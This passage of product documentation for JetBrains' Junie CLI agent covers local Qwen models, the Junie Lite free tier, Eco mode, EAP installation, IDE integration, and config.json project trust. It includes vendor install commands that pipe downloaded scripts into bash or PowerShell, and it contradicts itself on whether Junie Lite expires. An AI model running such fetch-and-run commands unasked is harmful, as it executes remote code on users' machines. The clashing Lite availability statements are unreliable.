| Disk | ~21 GB free | ~21 GB free |
| Drivers and runtimes | — | NVIDIA driver 581 or newer, Microsoft Visual C++ runtime |
{width="706"}

> On macOS, prefill is about four times slower on M4 than on M5, so loading the system prompt and the rest of the
> context takes noticeably longer there.
>
> {style="note"}

## Inference engines

Junie Local uses a different inference engine on each platform, so the model files and the installed engine differ:

- **macOS**: [Splash](https://github.com/incoai/splash), an inference engine for the Qwen models on Apple Silicon.
  Junie Local installs the MLX builds of the models.
- **Windows**: [llama.cpp](https://github.com/ggml-org/llama.cpp) with CUDA acceleration. Junie Local installs the
  GGUF builds of the same models.

Both engines use speculative decoding to speed up generation, but they draft tokens differently:

- On **macOS**, a separate DFlash2 draft model does the drafting.
- On **Windows**, multi-token prediction (MTP) is used.

## Supported models

Two models are available:

- **[Qwen3.6-27B](https://huggingface.co/Qwen/Qwen3.6-27B)**: the smaller and faster of the two, usable on a laptop
  with reasoning disabled.
- **[Qwen3.8-3.6-27B-blend](https://huggingface.co/JetBrains/Qwen3.8-3.6-27B-blend)**: a JetBrains model that merges
  the weights of Qwen3.8-27B and Qwen3.6-27B in equal proportions. It completes more coding tasks than Qwen3.6 while
  generating far fewer output tokens than Qwen3.8. See
  [Making Local AI Smarter and Faster](https://blog.jetbrains.com/junie/2026/09/smarter-local-al/) for the benchmarks.

The links above point to the original full-weight models. Junie Local does not download those: it installs 4-bit
quantized builds of them, so the models fit into the memory of a laptop or a single GPU. The quantized build is
chosen for your engine — MLX 4-bit on macOS, `Q4_K_M` GGUF on Windows.

On macOS, each model is paired with its own DFlash2 draft model, which the installer downloads together with it:
[Qwen3.6-27B-DFlash2](https://huggingface.co/JetBrains/Qwen3.6-27B-DFlash2) and
[Qwen3.8-3.6-27B-blend-DFlash2](https://huggingface.co/JetBrains/Qwen3.8-3.6-27B-blend-DFlash2).

## Quick start

If Junie CLI is already installed, run the `/local` command in an active session and pick a model on the setup
screen.

To install Junie CLI together with the local model in one run, use the Junie installer with `--local-model`:

<tabs>
    <tab title="macOS">
        <code-block lang="Console">curl -fsSL https://junie.jetbrains.com/install.sh | bash -s -- --local-model</code-block>
    </tab>
    <tab title="Windows">
        <code-block lang="PowerShell">powershell -NoProfile -Command "[Environment]::SetEnvironmentVariable('JUNIE_LOCAL_MODEL', '1', 'Process'); iex (irm 'https://junie.jetbrains.com/install.ps1')"</code-block>
    </tab>
</tabs>

The installer downloads the inference engine and the model (~15 GB on macOS, ~17 GB on Windows), verifies the
checksums, and writes the Junie CLI model configuration. Then start Junie CLI, run `/model`, and pick the installed
local model. The first response waits for the model to finish loading; later ones are faster.

## Install Junie Local

The `/local` command opens the setup screen inside Junie: it checks the system requirements first, then asks the
installer which models are available and lets you pick one. Models that are already installed are marked as such and
selecting one reinstalls it. The installer then runs and reports its progress on the same screen; keep the screen open
until the installation is done.

When at least one model is installed, `/local` opens the list of installed models instead. Choose **Install another
model** there to go through the flow again and add one more; the models live side by side.

> The command is available on machines that meet the [prerequisites](#prerequisites).
>
> {style="note"}

In [ACP clients](Junie-CLI-ACP.md), `/local` runs the same install flow without a TUI screen: it checks requirements,
asks for confirmation through the client, streams install progress as tool-call updates, refreshes discovered models
when installation succeeds, can switch the session to the installed model, and lets you configure shared local inference
settings (maximum context size and memory release timeout). It is advertised only on supported
macOS hardware and to ACP clients that support form elicitation. On Windows, `/local` is available only in the Junie
CLI terminal UI.

Downloads are resumable and every unpacked artifact is marked as installed, so a re-run only fetches what is missing.

Each model version installs separately and gets its own Junie CLI model configuration, so the versions live side by
side and installing one leaves the other untouched.

After installation, the models are available in the `models` directory of the Junie Local installation. The layout
depends on the engine:

- **macOS**, `~/.local/share/junie-local/models/`, one directory per model:
    - **`Qwen3.6-27B-MLX-4bit/`**: the main model (~15 GB).
    - the matching DFlash2 draft model used for speculative decoding (~1 GB), in its own directory next to it.
- **Windows**, `~\.local\share\junie-local\models\`, one GGUF file per artifact:
    - **`Qwen3.6-27B-Q4_K_M.gguf`**: the main model (~16 GB).
    - **`mmproj-Qwen3.6-27B-Q8_0.gguf`**: the multimodal projector (~0.6 GB).

Junie CLI is configured automatically: the installer writes a [custom model profile](Custom-LLM-models.md) to
`$JUNIE_HOME/models/` that points at `http://localhost:19239/v1/chat/completions`. The `/local` setup screen selects
the new model in the running session; after a standalone installer run, run `/model` in Junie CLI and pick the
installed model. You can switch models later with the same command.

> The first response in a new project may take longer due to initial prompt processing (prefill). Subsequent
> responses will be faster, as the model caches previously processed context.
>
> Prefill and generation are compute-intensive operations that can generate significant heat. On macOS, if this is a
> concern, enable **Low Power Mode** in macOS Settings — it will reduce heat at the cost of some performance.
>
> {style="note"}

## Update the engine

The inference engine is updated separately from Junie CLI. In Junie CLI, run `/local` and press `Ctrl+R`; the
shortcut is shown on the screen only when a newer engine is available. The installed models stay in place.

## Engine control

Junie starts the engine itself whenever the local model is selected, including after a reboot, and stops it once the
last Junie instance using it exits. The engine keeps loading the model in the background after it starts, so the first
request through Junie waits for it to become ready.

The bundled `serverctl` script is only needed to control the engine outside Junie. On macOS it is
`~/.local/share/junie-local/current/serverctl.sh`; on Windows it is `serverctl.ps1` in the installed engine version
directory under `~\.local\share\junie-local\versions\`:

| Command | Description |
|---|---|
| `start` | Launch the server |
| `stop` | Graceful shutdown |
| `status` | Lifecycle phase and inference progress |
| `wait` | Poll the status until the engine is ready |
| `health` | Health check |
| `uninstall <model>` | Remove a single installed model |
| `uninstallAll` | Stop the engine and remove the installation with every model |
{width="706"}

To remove one model, open its entry on the `/local` screen and choose **Remove**. Junie runs `serverctl uninstall <model>` and deletes the generated model
configuration, leaving the engine and the other installed models in place. When the removed model is the last one the
engine serves, Junie falls back to `serverctl uninstallAll` instead, so no engine is left running without a model.

To remove Junie Local entirely, choose **Remove all models** on the `/local` screen. Junie runs
`serverctl uninstallAll`, which stops the engine and deletes the installation together with every generated model
configuration.

#### Junie Lite

# Junie Lite

<show-structure for="chapter" depth="2"/>

Junie Lite is a free baseline model tier for Junie, JetBrains' coding agent. It is not a trial, not a
limited-time sample, and it does not expire or count down.

The model currently powering Junie Lite is OpenAI GPT-6 Luna. This is an implementation detail, not a
commitment: JetBrains may change the underlying model over time without notice. What is fixed is the
tier itself — a free baseline, always available.

## Quick start

1. Sign in with a valid JetBrains account in Junie — via JetBrains Air in your IDE, or [Junie CLI](Junie-CLI.md).
2. Junie Lite access is granted automatically on your first request to the model. No opt-in, no separate
   signup, and no card required.
3. To select Junie Lite manually instead of letting Junie route to it, run `/model` in Junie CLI.
   See [Selecting a model manually](#selecting-a-model-manually).

The rest of this page explains each of these steps in detail.

## Selecting a model manually {id="selecting-a-model-manually"}

In JetBrains Air or Junie CLI, open the model selector, or run `/model`, to see the available models and
select **Junie Lite** directly.

![Model selector with Junie Lite](junie_lite_model_selector.png){width="706"}

For model selection in headless and scripted runs, see [Model selection](Junie-CLI-Model-selection.md).
For the `/model` command reference, see [Slash commands](Slash-commands.md).

## Which model powers Junie Lite

Junie Lite currently runs on OpenAI GPT-6 Luna. JetBrains may swap the underlying model over time — for
example, to a different GPT version, or to another JetBrains or third-party model — without a change to
the Junie Lite tier itself or advance notice.

Do not build workflows around the specific model name; build around the tier.

## Usage limits and quotas

Junie Lite does not publish a quota number, because the underlying model can change. *Virtually
unlimited* describes normal use, not literally uncapped requests — the underlying model has its own
capacity ceiling.

If a model's own capacity limit is reached, requests stop rather than falling back to another model —
there is no downgrade path from Junie Lite. Junie Lite also does not publish a tool-call count limit.

## Availability

Junie Lite is included automatically with every JetBrains account: free accounts, and active AI Pro and
AI Ultimate license holders. It is available in JetBrains Air in your IDE. In Junie CLI, signing in with a
JetBrains account includes Junie Lite. Junie API-key authentication and legacy AI Enterprise profiles do not
include it. IDE Services can offer Junie Lite when the server advertises it.

Junie Lite is available until 31 December 2026.

> Junie Lite is not available for Central CLI and AI Seats users.
> Junie Lite is not available inside JetBrains AI Assistant.
>
> {style="note"}

## FAQ

### Is Junie Lite a trial?

No. It is a standing free tier, not a trial — it does not expire or count down.

### What model powers Junie Lite?

Currently OpenAI GPT-6 Luna. This may change without notice; the tier name stays the same.

### Can I select Junie Lite manually?

Yes. In Junie CLI, run `/model`. In JetBrains Air, use the model selector. See
[Selecting a model manually](#selecting-a-model-manually).

### What happens if I hit the capacity limit?

If a model's own capacity limit is reached, requests stop rather than falling back to another model —
there is no downgrade path from Junie Lite.

### Why doesn't JetBrains publish a specific quota number for Junie Lite?

Because the underlying model can change over time, and a published number would tie the tier to
whatever model happens to power it today. Junie Lite is described as virtually unlimited for normal use
rather than as a fixed allowance.

## Related documentation

- [Junie Eco mode](Junie-Eco.md)
- [Junie CLI](Junie-CLI.md)
- [Junie Local](Junie-Local.md)
- [Model selection](Junie-CLI-Model-selection.md)
- [Slash commands](Slash-commands.md)

#### Junie Eco mode

# Junie Eco mode

<show-structure for="chapter" depth="2"/>

Eco mode is a cost-saving run mode for Junie. When it is on, Junie plans the task with the model
you selected and implements the change with a cheaper implementation model.

The goal is to keep the planning phase on a stronger model while spending fewer credits on the longer
implementation phase. With this approach we can achieve the same overall quality for around half the
price on our internal benchmarks for coding tasks. Eco mode is available in interactive Junie CLI and
in ACP clients such as JetBrains Air.

## Quick start

1. Sign in with a JetBrains account in Junie CLI or JetBrains Air, or use a BYOK provider that offers
   the cheaper implementation model.
2. Open the model selector with `/model`, or use the model control in JetBrains Air.
3. Choose a model and effort level that support Eco mode.
4. Turn Eco mode **On**.
5. Run a normal coding task. Junie plans with your selected model, then implements with a cheaper
   model.

The rest of this page explains how Eco mode works, how to turn it on or off, and when it is
available.

## How Eco mode works

Without Eco mode, Junie uses your selected model for the whole task.

With Eco mode on:

1. **Planning**: Junie explores the codebase and produces an implementation plan with the selected
   model and effort.
2. **Implementation**: after a successful plan, Junie switches to a cheaper implementation model
   available through the same provider route and carries out the plan. This model may come from a
   different model vendor than your planning model.

Eco mode is intended for tasks whose deliverable is a lasting code change in the repository. For
other work — answers, exploration, environment setup, one-off scripts, or running something without
keeping the change — Junie may keep the selected model for the whole task even when Eco mode is on.

The cheaper implementation model is chosen by Junie. It can change over time.

> Eco mode is not the same as [Junie Lite](Junie-Lite.md). Junie Lite is a free baseline model tier.
> Eco mode is a run-time split between a planning model and a cheaper implementation model on top of the
> model you already selected.
>
> {style="note"}

## Turn Eco mode on or off

### Junie CLI

1. Run `/model` to open the model selector.
2. Select a model that supports Eco mode.
3. Set the effort level with the left and right arrow keys if needed.
4. Press <shortcut>Space</shortcut> to toggle the **Eco** column between **On** and **Off**.
5. Confirm the selection.

When Eco mode is on and available, the prompt toolbar label includes **Eco** next to the model and
effort — for example, `Claude Opus 5.5 High Eco`.

### JetBrains Air and other ACP clients

In ACP clients, Eco mode appears as a boolean **Eco mode** session option while an explicit model is
selected and the current effort accepts Eco mode.

### Defaults and persistence

- For a model that supports Eco mode, Junie starts with Eco mode **On** until you turn it off.
- The preference is saved **per model**, so switching models restores that model's last Eco setting.

## When Eco mode is available

Eco mode is offered only when all of the following are true:

- You are in an interactive Junie CLI session or an ACP session.
- The selected model supports Eco mode at the current effort level.
- The provider route of the selected model (for example, JetBrains AI or a BYOK key) offers the
  cheaper implementation model.

Eco mode does not apply in these cases even if the preference is On:

- **Headless / CI runs**: Eco mode is not included outside interactive and ACP sessions.
- **Remote bridge prompts**: a prompt that continues a `/remote` bridge session does not run under
  Eco mode.
- **Unsupported model or effort**: the selector shows **—** in the Eco column, or Junie reports that
  Eco mode is not available for this model and effort combination.
- **Missing implementation model**: if the provider route cannot serve the cheaper implementation model,
  Eco mode is not offered.

> Not every model supports Eco mode, and support can depend on the effort level. If the Eco column
> shows **—**, pick another model or effort, or leave Eco off.
>
> {style="note"}

## FAQ

### Is Eco mode a separate model?

No. It is a run mode on top of the model you selected. Planning uses that model and implementation may
use a cheaper model.

### Does Eco mode always save credits?

It is designed to reduce cost on code-change tasks by moving implementation to a cheaper model. The
amount saved varies by task. Short answers or tasks that never enter the implementation phase may not
show a difference.

### Why is Eco mode missing for my model?

The model may not support Eco mode, the current effort may not allow it, or the provider route may
not offer the implementation model. In the Junie CLI selector, unsupported rows show
**—** under **Eco**.

### Is my code handled differently in Eco mode?

Eco mode sends the implementation phase to a different, cheaper model. That model is served through the
same provider route you selected, but it may come from a different model vendor than your planning model.
If you want planning and implementation to stay on your selected model, turn Eco mode off.

### How is Eco mode different from effort level?

Effort controls how hard the selected model thinks. Eco mode controls whether implementation may
move to a cheaper model after planning.

## Related documentation

- [Junie Lite](Junie-Lite.md)
- [Junie CLI](Junie-CLI.md)
- [Model selection](Junie-CLI-Model-selection.md)
- [Slash commands](Slash-commands.md)

#### Early Access Program (EAP)

# Early Access Program (EAP)

<show-structure for="chapter" depth="2" />

The Early Access Program (EAP) gives you access to pre-release versions of Junie CLI with the latest features and improvements
before they are generally available.

On macOS and Linux, try [sandbox mode](Junie-CLI.md#sandbox-mode) with `/sandbox` in the TUI or ACP,
or launch with `junie --sandbox`. ACP also accepts `/sandbox on` and `/sandbox off`; a launch-time `--sandbox`
override prevents changing the mode in either interface.
Sandbox mode is not yet available on Windows.

On Linux, the EAP package bundles the sandbox runtime (`srt` and its matching `apply-seccomp` helper), but sandbox mode
also needs system `bubblewrap`, `socat`, and `ripgrep`. On Debian or Ubuntu, install them with
`sudo apt-get install bubblewrap socat ripgrep`. Optionally install `strace` to get reports of blocked writes.
For details, see the prerequisites in [sandbox mode](Junie-CLI.md#sandbox-mode).

> By participating in the EAP, you agree to the [JetBrains Junie Terms of Service](https://www.jetbrains.com/legal/docs/terms/jetbrains-junie/),
> including the EAP-specific terms. "EAP" means any of the pre-release versions of the product made available under these Terms
> as determined by JetBrains.
> {style="note"}

## Join the EAP {id="join-eap"}

The EAP is free to join and includes a monthly usage quota at no cost. To request access, fill out the [Contact Form](https://intellij-support.jetbrains.com/hc/en-us/requests/new?ticket_form_id=66731).

We are actively looking for developers working with the following languages and technologies:

- C and C++
- PHP
- Rust
- Java

If you work with any of these languages, we especially encourage you to apply.

## Install the Early Access version {id="install-eap"}

To install the Early Access version of Junie CLI, run the following command in your terminal:

<tabs>
    <tab title="Linux / macOS">
        <code-block lang="Console">curl -fsSL https://junie.jetbrains.com/install-eap.sh | bash</code-block>
    </tab>
    <tab title="Windows">
        <code-block lang="PowerShell">powershell -NoProfile -Command "iex (irm 'https://junie.jetbrains.com/install-eap.ps1')"</code-block>
    </tab>
</tabs>

To verify the installation, restart your shell if needed and run:

<code-block lang="Console">junie --version</code-block>


## Switch between EAP and stable versions {id="switch-versions"}

To switch back to the stable version, remove the local Junie launcher first:

<tabs>
    <tab title="Linux / macOS">
        <code-block lang="Console">rm ~/.local/bin/junie</code-block>
    </tab>
    <tab title="Windows">
        <code-block lang="PowerShell">Remove-Item "$HOME\.local\bin\junie.bat"</code-block>
    </tab>
</tabs>

Then install the stable version using the standard installation command:

<tabs>
    <tab title="Linux / macOS">
        <code-block lang="Console">curl -fsSL https://junie.jetbrains.com/install.sh | bash</code-block>
    </tab>
    <tab title="Windows">
        <code-block lang="PowerShell">powershell -NoProfile -Command "iex (irm 'https://junie.jetbrains.com/install.ps1')"</code-block>
    </tab>
</tabs>

For more details on the standard installation process, see the [Quickstart](Junie-CLI.md).

#### Integration with JetBrains IDEs

# Integration with JetBrains IDEs

<show-structure for="chapter" depth="3" />

This page describes how Junie CLI integrates with JetBrains IDEs, what products are supported, which features depend on the JetBrains IDE connection, and how to inspect the connection with `/ide`.

## What JetBrains IDE integration does

When JetBrains IDE integration is available, Junie CLI can connect to the Junie plugin running inside a JetBrains IDE for the same project and use JetBrains IDE awareness for that session.

This improves features that depend on project understanding inside the IDE, such as symbol-aware search, safer code edits, code inspections, test workflows, and product-specific actions.

JetBrains IDE integration requires the Junie IDE plugin. For installation and setup details, see [Junie IDE plugin](Junie-IDE-plugin.md).

JetBrains IDE integration is passive from the CLI side:

- The IDE plugin becomes available automatically when you open the same project.
- The CLI discovers running IDE sessions automatically.
- The CLI selects the best matching JetBrains IDE for the current working directory.
- The CLI connects to the JetBrains IDE only when IDE-backed features are needed or when you inspect the state with `/ide`.

> Junie CLI currently supports only JetBrains IDEs for this integration. It does not connect to non-JetBrains editors or IDEs.
> {style="note"}

## Supported JetBrains IDEs

The current IDE discovery implementation supports these JetBrains IDEs:

- [Android Studio](https://developer.android.com/studio)
- ![CLion](CLion_icon.png){width="25"} [CLion](https://www.jetbrains.com/clion/)
- ![GoLand](GoLand_icon.png){width="25"} [GoLand](https://www.jetbrains.com/go/)
- ![IntelliJ IDEA](IntelliJ_IDEA_icon.png){width="25"} [IntelliJ IDEA](https://www.jetbrains.com/idea/)
- ![PhpStorm](PhpStorm_icon.png){width="25"} [PhpStorm](https://www.jetbrains.com/phpstorm/)
- ![PyCharm](PyCharm_icon.png){width="25"} [PyCharm](https://www.jetbrains.com/pycharm/)
- ![Rider](Rider_icon.png){width="25"} [Rider](https://www.jetbrains.com/rider/)
- ![RubyMine](RubyMine_icon.png){width="25"} [RubyMine](https://www.jetbrains.com/ruby/)
- ![RustRover](RustRover_icon.png){width="25"} [RustRover](https://www.jetbrains.com/rust/)
- ![WebStorm](WebStorm_icon.png){width="25"} [WebStorm](https://www.jetbrains.com/webstorm/)

Support means that the CLI can detect installed and running instances of these products and match them to the current 
project when the [Junie plugin](Junie-IDE-plugin.md) is available.

## What features are affected

The JetBrains IDE connection affects user-visible features that benefit from the IDE understanding your project.

In practice, JetBrains IDE integration can improve tasks such as:

- Code search with symbol awareness and project indexes.
- Code edits that use the IDE understanding of your project structure.
- Code inspections and structure-aware analysis.
- Test discovery and test execution from the IDE project context.
- Refactorings and other project-aware changes.
- Product-specific workflows in IDEs such as CLion or Rider.

JetBrains IDE integration also improves `@` completions in the prompt. When the IDE is connected, Junie CLI can suggest not only project files and folders, but also classes and symbols known to the connected JetBrains IDE.

The CLI can also use JetBrains IDE context for the session, such as which files are currently open in the IDE.

If no JetBrains IDE is connected, Junie CLI can still work, but IDE-backed capabilities are unavailable.

## Requirements

For JetBrains IDE integration to work:

- Open the target project in a supported JetBrains IDE.
- Make sure the Junie plugin is installed and running.
- Open the same project so the IDE integration can start.
- Run Junie CLI from the same project or a child directory of that project.

If the project paths do not match, the CLI will not select that IDE session.

## Use the `/ide` command

Use `/ide` in Junie CLI to inspect the current JetBrains IDE integration state.

What `/ide` does:

- Lists running IDEs and their states.
- Allows you to switch between multiple IDEs and projects.
- Helps install the plugin if it is missing.

### Possible states

| State | Meaning |
|------|---------|
| `Connected` | The CLI is connected to that JetBrains IDE and can use JetBrains IDE-backed features |
| `Connecting…` | The CLI found a matching JetBrains IDE and is opening the connection |
| `Auth required` | The JetBrains IDE session is running, but the current connection is no longer authorized |
| `Error` | The JetBrains IDE was found, but the connection failed for another reason |
| `Ready` | The Junie plugin for that JetBrains IDE is available and can be selected |
| `Missing` | The Junie plugin is not installed for that JetBrains IDE |
| `Not responding` | The Junie plugin is installed, but it is not responding |
| `Unsupported` | That JetBrains IDE version is too old for Junie IDE integration |
{width="706"}

### Notes

- `/ide` is a status command. It does not start a JetBrains IDE or enable JetBrains IDE integration by itself.
- The available features depend on the connected JetBrains IDE, the open project, and which capabilities are available in that session.
- If several JetBrains IDEs are running, the CLI prefers the one whose project path matches the current working directory most closely.
- `/ide` reports only JetBrains IDE integration state. It does not represent support for other editors or IDEs.

## Troubleshooting

| Problem | What to check |
|---------|---------------|
| `/ide` shows `Missing` | Install the Junie plugin for that JetBrains IDE, then wait a moment and run `/ide` again |
| `/ide` shows `Auth required` | Restart the JetBrains IDE, then run `/ide` again. If the problem stays, inspect `~/.junie/logs/junie.log` |
| `/ide` shows `Not responding` | Check whether the Junie plugin is enabled and update it to the latest version if needed |
| `/ide` shows `Error` | Check `~/.junie/logs/junie.log` for the connection error and verify that the JetBrains IDE project path matches the CLI working directory |
| `/ide` shows `Unsupported` | Update that JetBrains IDE to version `2026.1` or newer |
| `/ide` shows few available features after connecting | Verify that the JetBrains IDE session is fully loaded for that project and that the required JetBrains IDE features are available for that product and project |
{width="706"}

## Related documentation

- [Using Junie in the terminal](Junie-CLI.md)
- [Junie for ACP clients](Junie-CLI-ACP.md)
- [Junie IDE plugin](Junie-IDE-plugin.md)

#### config.json

# config.json

Junie CLI can load settings from JSON configuration files in addition to command-line flags and environment variables.
Configuration files are useful when you want to keep shared project defaults in the repository or define personal defaults once for all projects.

## Default configuration locations

By default, Junie CLI looks for `config.json` in these locations:

* **User scope**: `~/.junie/config.json`
* **Project scope**: `<project-root>/.junie/config.json`

The project-level configuration is intended for settings that should be shared with the whole team.
The user-level configuration is intended for personal defaults on your machine.

## Project trust

Interactive Junie CLI sessions ask for a trust decision before loading project configuration from a project that has no valid stored trust marker:

1. **Keep untrusted** — continue with isolated temporary project Junie storage.
2. **Trust this project** — trust only the canonical project directory.
3. **Trust all projects in `<parent>`** — trust the canonical parent directory and projects below it.

Junie canonicalizes project and scope paths and resolves symbolic links before evaluating trust. Exact trust applies only to that project. Parent trust applies to projects at or below the displayed canonical parent, using path-aware containment rather than string-prefix matching. A valid exact or ancestor marker lets a matching project start without another prompt.

An untrusted project remains the workspace for ordinary file operations, but Junie does not implicitly load project configuration, MCP servers, hooks, extensions, models, plans, demos, custom agents or commands, skills, root or project Junie guidelines, project memory, or automatic migration/onboarding sources. Instead, Junie uses a writable temporary project Junie directory outside the repository. MCP servers, skills, and commands added during the session use that directory and are removed when the CLI process closes. Global sources under Junie Home remain enabled.

After the interactive UI opens an untrusted project, its startup header explains that project files remain available while project-provided Junie configuration is not loaded.

Paths supplied explicitly through CLI options or environment variables, including `--config-location`, remain enabled because the user selected them deliberately.

Junie stores only a project-trust authentication key in macOS Keychain, Windows Credential Manager, or Linux Secret Service. If native secure storage is unavailable or unusable, the key is kept in an owner-only `authentication-key` file inside the same trust directory instead, so your decision is remembered on headless machines and in containers. Each exact-project or parent-directory scope has a separate authenticated marker under `<Junie Home>/trust`; the default location is `~/.junie/trust`. The marker contains its kind and canonical path, but cannot grant trust unless its integrity code matches that key. Deleting an exact marker revokes that project; deleting a parent marker revokes inherited trust for projects below it on the next CLI process. Keeping a project untrusted does not create a denial marker.

If a marker still cannot be written and verified, the trust selection applies to the current run only, and Junie says so once so that you know it will ask again next launch. Neither the key nor trust markers are written to `settings.json` or the plaintext `secure_credentials.json` fallback.

Interactive UI launches always resolve project trust and prompt when no valid exact-project, ancestor, or verified linked Git worktree marker exists. Non-interactive JSON, ACP, and Gateway launches (as well as child repository roots) also enforce project trust: if no valid trust marker or verified linked Git worktree trust exists, they keep the project untrusted and isolate `<project-root>/.junie` (printing a notice to `stderr` in headless runs when `.junie` files are skipped). In trusted automation or CI pipelines, pass `--trust-project` or set `JUNIE_TRUST_PROJECT=true` to trust the project directory for the current process without writing persistent trust markers (the user home directory is never trusted, and ambient `CI=true` does not grant trust automatically).

## Configuration precedence

`config.json` files are merged together, and command-line flags override their values.
When the same setting is defined in multiple `config.json` files, Junie resolves it in this order
(highest priority first):

1. Command-line flags
2. Project configuration from `<project-root>/.junie/config.json` when the CLI project is trusted
3. User configuration from `~/.junie/config.json`

For example, if `~/.junie/config.json` sets `"model": "sonnet"`, the project config sets `"model": "gpt"`,
and you run `junie --model opus`, the effective model is `opus`.

User settings stored in `~/.junie/settings.json` are a separate channel and are not part of this
`config.json` merge. There is no single global precedence across both channels: settings such as the
model, provider, brave mode, and effort each resolve through their own consumer path, so a value from
`config.json` does not simply override, or get overridden by, a value from `settings.json`.

## Add extra configuration files

To load additional configuration files, use `--config-location`.
You can specify it multiple times:

```bash
junie \
  --config-location /opt/company/junie/config.json \
  --config-location ./configs/junie.local.json
```

Explicit configuration locations are loaded even when the CLI project is untrusted.

To disable loading from the default user and project locations, use `--config-default-locations false`.

For CI, you can use the equivalent environment variables:

| Environment variable | CLI equivalent | Description |
|---|---|---|
| <code-block>JUNIE_CONFIG_LOCATION</code-block> | <code-block>--config-location</code-block> | Additional configuration file paths. Can be specified multiple times. |
| <code-block>JUNIE_CONFIG_DEFAULT_LOCATIONS</code-block> | <code-block>--config-default-locations</code-block> | Enable or disable loading `config.json` from the default user and project locations. Defaults to `true`. |

## Supported configuration fields

The following JSON fields are currently supported in `config.json`:

| Field | Description |
|---|---|
| `model` | Default model to use. For supported built-in model IDs and custom model profiles, see [Model selection](Junie-CLI-Model-selection.md) and [Custom LLM models](Custom-LLM-models.md). |
| `effort` | Default reasoning effort for the configured `model`. Requires `model`, which can come from another configuration file. An effort you choose for that model takes precedence, and other models are not affected. |
| `provider` | Default BYOK provider. For supported provider values, see [LLM providers](Junie-CLI-Model-selection.md#llm-providers). |
| `brave` | Enables brave mode by default. |
| `flags` | Additional feature flags. |
| `mcp-locations` | Extra folders where Junie should search for MCP configurations. |
| `mcp-default-locations` | Enable or disable the default MCP locations. |
| `skill-locations` | Extra folders where Junie should search for agent skills. |
| `skill-default-locations` | Enable or disable the default skill locations. |
| `command-locations` | Extra folders where Junie should search for custom slash commands. |
| `command-default-locations` | Enable or disable the default custom slash command locations. |
| `agent-locations` | Extra folders where Junie should search for custom agents. |
| `agent-default-locations` | Enable or disable the default custom agent locations. |
| `model-locations` | Extra folders where Junie should search for custom model profiles. |
| `model-default-locations` | Enable or disable the default model locations. |
| `auto-update` | Enable or disable automatic update checks. |
| `guidelines-location` | Path to the guidelines file Junie should use. |
| `byok` | Default BYOK API keys for supported providers. |
| `proxies` | Custom proxy endpoints for routing LLM traffic. |
| `hooks` | Shell commands to run on session lifecycle events. See [Hooks](Junie-CLI-hooks.md). |

Relative paths in `config.json` are resolved relative to the folder that contains that configuration file.

For safety, `hooks` and `brave` from the default project configuration file are ignored.
Use `~/.junie/config.json` for personal hooks and brave mode, or pass a configuration file explicitly with `--config-location`.

## Keymap and shortcuts

Junie CLI adapts its bundled shortcuts to your operating system, terminal, and keyboard protocol in all builds.

Keymap selection and shortcut editing are available in Early Access. See [Customize keyboard shortcuts](Junie-CLI-keybindings.md) to get started.

The stable build uses bundled shortcuts and compatibility overlays only. It leaves your saved keymap selection, personal presets, and shortcut overrides unchanged without applying them. Junie CLI does not read project-local `./.junie/keybindings.json` files.

### Keymap selection and Auto mode

In `/settings`, select **Keymap** (`selectedKeymap` in `~/.junie/settings.json`) to choose how base shortcuts are resolved:

- **Auto** (default): starts from `default` and merges every matching built-in and custom overlay ordered by priority (`10` OS, `20` IDE, `30` multiplexer, `100` default for custom drop-in overlays):
  - `macos` promotes macOS `Cmd` and `Option` editing chords while keeping Legacy fallbacks.
  - `windows` matches both native Windows and WSL (`WSL_DISTRO_NAME` / `WSL_INTEROP`), promoting `alt+v` for image paste when the Windows host terminal owns `Ctrl+V`.
  - `jetbrains-ide` matches JetBrains IDE Terminal on Windows, Linux, and WSL (promoting `alt+n` ahead of `ctrl+n` for notifications, promoting `alt+v`/`alt+shift+v` for image paste, appending `ctrl+x` as a non-`Esc` cancel fallback, and adding silent `alt+o/r/b/t` fallbacks when *Override IDE shortcuts* is disabled).
  - `jetbrains-ide-macos` matches JetBrains IDE Terminal on macOS (keeping `Option+Left`/`Option+Right` ahead of `Ctrl+Left`/`Ctrl+Right` and appending `ctrl+x` as a non-`Esc` cancel fallback).
  - `tmux`, `zellij`, and `screen` detect `$TMUX`, `$ZELLIJ`, and `$STY` and move conflicting multiplexer prefix/mode shortcuts onto conflict-free chords.
- **Bundled keymaps**: `/settings` shows `Auto`, `Default`, manual built-in presets such as `Emacs` (which uses `"extends": "auto"` to inherit your OS/terminal overlays while mapping `Ctrl+B/F/P/N/K/D` in `input`), and the environment overlays matching your current OS, terminal, and protocol. Any custom keymaps and any previously saved keymap from synced settings are also preserved.
- **Custom keymaps**: a preset can declare `"extends": "auto"` (or a specific preset ID), `"priority"`, and `"when"` (`os`, `terminal`, `protocol`, `envPresent`, `envAbsent`, `envEquals`). Presets with a `when` block participate in **Auto** matching automatically (default priority `100`); presets without `when` are manual-only. Unknown `os`, `terminal`, or `protocol` values trigger startup warnings.

### Editing shortcuts in `/settings`

At the top of the **Keymap** screen, a live 1-line status header shows the resolved keymap chain and detected keyboard protocol (for example, `Keymap: Auto (macOS + tmux) · Protocol: Kitty` or `Legacy (...)`), followed by a search box and a grouped table (`Global`, `Text Selection`, `Chat`, `Prompt Input`, `Viewport Scroll`). Each row displays its bindings in true priority order; the first binding supported by your current terminal is highlighted as the active UI hint, unsupported Kitty chords appear dimmed, and later supported fallbacks appear muted (or **Not set**).

1. Search and list navigation stay active together: start typing immediately to filter by action name, context, action ID, or shortcut chord (spacing and aliases are normalized, so `ctrl+n`, `Ctrl + N`, `ctrl n`, `cmd+backspace`, and `super+backspace` all match) while the first matching action stays highlighted.
2. Select an action with `Up` or `Down` (context headers are skipped automatically), then use `Left` and `Right` to highlight any shortcut on the row. Small `‹` and `›` markers appear only around the highlighted shortcut, and only for directions that are available; click a marker to move that binding earlier or later. Other shortcuts, `+`, and `Not set` have no reorder markers.
3. You can also reorder the highlighted shortcut with `Ctrl+B` / `Ctrl+F`, `Ctrl+Left` / `Ctrl+Right`, or `Alt+Left` / `Alt+Right` if your terminal forwards them. These editor controls are not configurable in the keymap. For example, `tmux` uses `Ctrl+B` as its default prefix.
4. Hover over a row to highlight it and reveal its `+` without changing keyboard selection. Click `+` (or `Not set` on an unbound row) to start recording a new shortcut immediately. To replace a shortcut, click it to select it, then press `Enter`. Clicking the action name selects the row without recording.
5. Press the new combination (including modified letters, symbols, arrows, `Enter`, `Tab`, `Backspace`, `Delete`, `Home`, `End`, `PageUp`, `PageDown`, or function keys).
   A valid combination starts saving immediately, without running the action or requiring `Enter` confirmation.
   Fixed controls take priority where they handle the key. For example, `Tab` still completes input in the prompt, even if you bind it to another action.
